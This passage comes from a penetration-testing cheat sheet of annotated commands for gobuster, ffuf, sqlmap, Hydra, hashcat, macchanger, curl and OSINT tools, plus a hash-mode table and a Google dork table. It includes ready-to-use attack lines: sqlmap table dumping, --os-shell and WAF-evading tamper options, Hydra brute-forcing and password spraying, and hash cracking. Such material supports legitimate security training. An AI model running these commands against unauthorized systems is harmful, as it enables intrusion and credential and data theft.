gobuster vhost -u <target> -w <wordlist> -k # Brute-forces virtual hosts while ignoring TLS certificate errors 
gobuster dns -d <domain> -w <wordlist> # Brute-forces subdomains via DNS resolution for the given domain 
gobuster dns -d <domain> -w <wordlist> -r <resolver IP> # Brute-forces subdomains using a specific DNS resolver (e.g. an internal DC) 
gobuster dns -d <domain> -w <wordlist> -i # Brute-forces subdomains and displays resolved IP addresses
gobuster fuzz -u <target>?FUZZ=value -w <wordlist> # Fuzzes arbitrary URL locations (parameter positions, values, headers)

## FFUF

ffuf -u http://<target>/FUZZ -w <wordlist> # Basic directory brute-forcing, FUZZ marks the injection point
ffuf -u http://<target>/FUZZ -w <wordlist> -mc 200,301,302 # Only shows responses with the specified status codes 
ffuf -u http://<target>/FUZZ -w <wordlist> -fc 404 # Filters out responses by status code (here: hides 404s)
ffuf -u http://<target>/FUZZ -w <wordlist> -fs <size> # Filters responses by size (removes default/identical page sizes)
ffuf -u http://<target>/FUZZ -w <wordlist> -ac # Auto-calibrates filters by detecting and hiding default response characteristics
ffuf -u http://<target>/FUZZ -w <wordlist> -recursion -recursion-depth 2 # Recursive brute-forcing, follows discovered directories up to depth 2
ffuf -u http://<target> -w <wordlist> -H "Host: FUZZ.<target>" -fs <size> # Virtual host discovery via the Host header, filtering the default response size
ffuf -u http://FUZZ.<domain> -w <wordlist> -fs <size> # Subdomain enumeration by resolving each candidate directly 
ffuf -u "http://<target>/index.php?FUZZ=value" -w <wordlist> -fs <size> # Fuzzes GET parameter names (filters default size) 
ffuf -u "http://<target>/index.php?<param>=FUZZ" -w <wordlist> -fs <size> # Fuzzes GET parameter values 
ffuf -u http://<target>/ -w <wordlist> -X POST -d "username=FUZZ&password=x" -fs <size> # Fuzzes POST body values 
ffuf -u http://<target>/ -w <wordlist> -H "X-Header: FUZZ" # Fuzzes HTTP header values 
ffuf -u http://<target>/FUZZ -w <wordlist> -t 100 # Runs fuzzing with 100 concurrent threads 
ffuf -u http://<target>/FUZZ -w <wordlist> -o results.json -of json # Saves results to a JSON file (also supports html, csv, md) 
ffuf -u http://<target>/FUZZ -w <wordlist>:FILE1 -w <wordlist2>:FILE2 # Multi-fuzzing: uses two wordlists, refer to each as FILE1/FILE2 in the URL

## SQLMap

sqlmap -u "http://<target>/page.php?id=1" --batch # Tests the given URL parameter for SQL injection, auto-answering all prompts 
sqlmap -u "http://<target>/page.php?id=1" -p id # Targets a specific parameter for injection testing 
sqlmap -u "http://<target>/page.php?id=1" --dbs # Enumerates all database names once injection is confirmed 
sqlmap -u "http://<target>/page.php?id=1" -D <database> --tables # Lists tables within the specified database 
sqlmap -u "http://<target>/page.php?id=1" -D <database> -T <table> --dump # Dumps all column contents from the specified table 
sqlmap -u "http://<target>/page.php?id=1" -D <database> -T <table> --columns # Lists columns of the specified table (step before targeted dumping) 
sqlmap -u "http://<target>/form.php" --forms --batch # Automatically parses and tests all forms on the page 
sqlmap -r request.txt --batch # Tests a saved Burp/raw HTTP request file (preserves cookies, headers, POST data) 
sqlmap -r request.txt --batch --level 3 --risk 2 # Raises test coverage: --level tests more parameters (incl. cookies/headers), --risk enables heavier payloads
sqlmap -r request.txt --batch --os-shell # Attempts to get an OS command shell on the DB server (requires DBA privileges and stacked queries)
sqlmap -u "http://<target>/" --crawl=2 --batch # Crawls the site up to depth 2 and tests all discovered URLs/parameters 
sqlmap -u "http://<target>/page.php?id=1" --cookie "PHPSESSID=<session>" # Uses a specific session cookie for authenticated testing 
sqlmap -u "http://<target>/page.php?id=1" --tamper space2comment --batch # Evades basic WAF/signature filters by modifying payloads in transit
sqlmap -u "http://<target>/page.php?id=1" --batch --flush-session # Retests the target, discarding cached results from previous runs

# Password Attacks

## Hydra

hydra -l <user> -P <wordlist> <target> ssh # Brute-forces SSH with a single username and a password list 
hydra -L <userlist> -P <wordlist> <target> ssh # Brute-forces SSH with a username list and password list 
hydra -l <user> -P <wordlist> <target> -t 16 ssh # SSH brute-force with 16 concurrent connections per service (default 16, lower for lockouts)
hydra -l <user> -P <wordlist> -f <target> ssh # Stops the attack after finding the first valid credential
hydra -l <user> -P <wordlist> <target> -s <port> ssh # Brute-forces SSH on a non-standard port 
hydra -l <user> -P <wordlist> <target> rdp # Brute-forces RDP with a username and password list 
hydra -l <user> -P <wordlist> <target> smb # Brute-forces SMB with a username and password list 
hydra -l <user> -P <wordlist> <target> ftp # Brute-forces FTP with a username and password list 
hydra -l <user> -P <wordlist> <target> winrm # Brute-forces WinRM (useful when SMB/RDP are blocked but 5985/5986 are open)
hydra -L <userlist> -P <wordlist> <target> http-get # Brute-forces HTTP Basic authentication
hydra -l <user> -P <wordlist> <target> http-post-form "/<login-path>:user=^USER^&password=^PASS^:<failure string>" # Brute-forces a login form: path, POST params (^USER^/^PASS^ are placeholders), and the error message indicating failure 
hydra -l root -P <wordlist> <target> mysql # Brute-forces MySQL root login with a password list 
hydra -l <user> -p <password> -M <targets.txt> ssh # Sprays one password against many hosts from a target list (credential spray)

Hashcat

hashcat -m <mode> <hash file> <wordlist> # Cracks hashes of the given mode using a dictionary attack (-a 0 is the default attack mode) 
hashcat -m <mode> --show <hash file> # Displays previously cracked hashes from the potfile without re-running 
hashcat -m <mode> <hash file> <wordlist> -r rules/best64.rule # Applies mutation rules to the wordlist (rule-based attack)
hashcat -m <mode> <hash file> -a 3 ?u?l?l?l?d?d?d?d # Mask attack: cracks hashes by trying every combination matching the pattern (?u uppercase, ?l lowercase, ?d digit, ?s symbol) hashcat -m <mode> <hash file> -a 3 <mask> --increment # Incrementally extends the mask length, trying shorter candidates first 
hashcat -b # Runs a benchmark of cracking speed for all (or selected) hash modes on your GPU/CPU
hashcat -m <mode> <hash file> <wordlist> -O # Uses optimized kernels (limits password length to 31 chars but speeds up cracking)

### Common Hash Modes

| #  | Mode   | Hash Type           | Description                                                    | Usage Example      |
| :- | :----- | :------------------ | :------------------------------------------------------------- | :------------------|
| 1  | 0      | MD5                 | Legacy web apps and databases.                                 | `hashcat -m 0`     |
| 2  | 100    | SHA1                | Legacy password storage.                                       | `hashcat -m 100`   |
| 3  | 1400   | SHA2-256            | Modern web apps and databases.                                 | `hashcat -m 1400`  |
| 4  | 1000   | NTLM                | Windows hashes from hashdump/secretsdump (SAM & NTDS).         | `hashcat -m 1000`  |
| 5  | 500    | md5crypt ($1$)      | Older Linux /etc/shadow.                                       | `hashcat -m 500`   |
| 6  | 1800   | sha512crypt ($6$)   | Modern Linux /etc/shadow.                                      | `hashcat -m 1800`  |
| 7  | 3200   | bcrypt ($2*$)       | Modern web apps.                                               | `hashcat -m 3200`  |
| 8  | 5600   | NetNTLMv2           | Network auth hashes captured with Responder.                   | `hashcat -m 5600`  |
| 9  | 13100  | Kerberos TGS-RC4    | Kerberoasting (impacket-GetUserSPNs -request output).          | `hashcat -m 13100` |
| 10 | 18200  | Kerberos AS-REP     | AS-REP Roasting (impacket-GetNPUsers output).                  | `hashcat -m 18200` | 
| 11 | 22000  | WPA-PBKDF2          | Converted WiFi handshake captures.                             | `hashcat -m 22000` |

# MAC Address Spoofing

## Network Interface Management
sudo ifconfig eth0 down # Disables the eth0 network interface so changes can be applied.
sudo ifconfig eth0 up # Re-enables the eth0 network interface after changes are made

## MAC Changer
sudo macchanger -m <mac address> eth0 # Changes the MAC address of eth0 to the specified value.
macchanger -s eth0 # Displays the current and original MAC address of eth0.

# URL
## Curl
curl -v <target> # Sends a verbose HTTP request, displaying headers and connection details
curl -I <target> # Sends a HEAD request, showing only response headers (quick banner/tech check)
curl -X POST -d "user=admin&pass=admin" <target> # Sends a POST request with URL-encoded form data
curl -X POST -H "Content-Type: application/json" -d '{"key":"value"}' <target> # Sends a POST request with a JSON body
curl -H "Header: value" <target> # Adds a custom HTTP header to the request
curl -A "<user-agent string>" <target> # Sets a custom User-Agent (useful for bypassing basic UA filtering)
curl -b "session=<cookie value>" <target> # Sends a request with a specified cookie
curl -c cookies.txt <target> # Saves response cookies to a file
curl -L <target> # Follows HTTP redirects automatically
curl -k <target> # Ignores SSL/TLS certificate validation errors
curl -o <file> <target> # Saves the response body to a local file
curl -u <user>:<pass> <target> # Sends a request with HTTP Basic Authentication
curl -x <proxy>:<port> <target> # Routes the request through a specified proxy 
curl --resolve <domain>:<port>:<ip> <target> # Forces resolution of a hostname to a specific IP (useful for virtual host testing)
curl -s -o /dev/null -w "%{http_code}\n" <target> # Silently fetches and prints only the HTTP status code
curl -v --http1.1 <target> # Forces the request to use HTTP/1.1 (useful for spotting protocol-related quirks)

# OSINT

## Subdomain Enumeration
curl -s https://crt.sh/\?q\=<target>&output=json | jq . # Queries crt.sh's certificate transparency logs for a domain and pretty-prints the JSON results
curl -s https://crt.sh/\?q\=<target>&output=json | jq . | grep name | cut -d":" -f2 | grep -v "CN=" | cut -d'"' -f2 | awk '{gsub(/\n/,"\n");}1;' | sort -u # Extracts and deduplicates subdomain names from crt.sh certificate results, excluding the "CN=" field
for i in $(cat subdomainlist);do host $i | grep "has address" | grep <target> | cut -d" " -f1,4;done # Resolves a list of subdomains to IPs, printing only entries matching the target domain (hostname + IP)
for i in $(cat subdomainlist);do host $i | grep "has address" | grep <target> | cut -d" " -f4 >> ip-addresses.txt;done # Resolves a list of subdomains and saves only the matching IP addresses to a file
shodan init <API key> # Authenticates the Shodan CLI with your API key (required once before using shodan commands)
for i in $(cat ip-addresses.txt);do shodan host $i;done # Queries Shodan for details on each IP in a list (open ports, services, banners)
dig any <target> # Queries all available DNS record types for a domain (deprecated/rate-limited by many resolvers — query individual types instead when possible)
dig A <target> # Queries the domain's IPv4 address record(s)
dig AAAA <target> # Queries the domain's IPv6 address record(s)
dig MX <target> # Queries the domain's mail exchange (MX) records
dig TXT <target> # Queries the domain's TXT records (often used for SPF, DKIM, domain verification)
dig NS <target> # Queries the domain's authoritative name server records
dig CNAME <target> # Queries the domain's canonical name (alias) record
dig AXFR <target> @<DNS server> # Attempts a DNS zone transfer, dumping all records for the domain if the server is misconfigured to allow it

## Spiderfoot
spiderfoot -l <ip>:<port>  # Starts the SpiderFoot web interface and listens on the specified IP address and port.

## Google Dorks

| #  | Dork        | Description                                               | Usage Example               |
| :- | :---------- | :-------------------------------------------------------- | :-------------------------- |
| 1  | site:       | Searches within a specific site.                          | site:example.com            |
| 2  | filetype:   | Searches for a specific file type.                        | filetype:pdf                |
| 3  | intitle:    | Searches for pages with specific words in the title.      | intitle:"login"             |
| 4  | inurl:      | Searches for pages with specific words in the URL.        | inurl:admin                 |
| 5  | cache:      | Displays pages stored in Google's cache.                  | cache:example.com           |
| 6  | link:       | Finds pages that link to a specific page.                 | link:example.com            |
| 7  | related:    | Finds sites similar to a specific site.                   | related:example.com         |
| 8  | intext:     | Searches for specific words within the page text.         | intext:"password"           |
| 9  | allintitle: | Searches for pages with all specified words in the title. | allintitle:login admin      |
| 10 | allinurl:   | Searches for pages with all specified words in the URL.   | allinurl:admin login        |
| 11 | allintext:  | Searches for pages with all specified words in the text.  | allintext:username password |
| 12 | define:     | Searches for the definition of a specific word.           | define:OSINT                |
| 13 | "keyword"   | Searches for an exact phrase.                             | "admin login"               |
| 14 | -keyword    | Excludes pages containing a specific word.                | password -example           |
| 15 | OR          | Searches for pages containing either of two words.        | login OR signup             |
| 16 | *           | Acts as a wildcard for any word.                          | intitle:"admin *"           |
| 17 | ..          | Searches for numbers within a range.                      | filetype:pdf 2020..2022     |
| 18 | info:       | Displays information about a specific site.               | info:example.com            |
| 19 | maps:       | Shows the map of a specific location.                     | maps:New York               |
| 20 | stocks:     | Shows stock information for a specific company.           | stocks:GOOG                 |


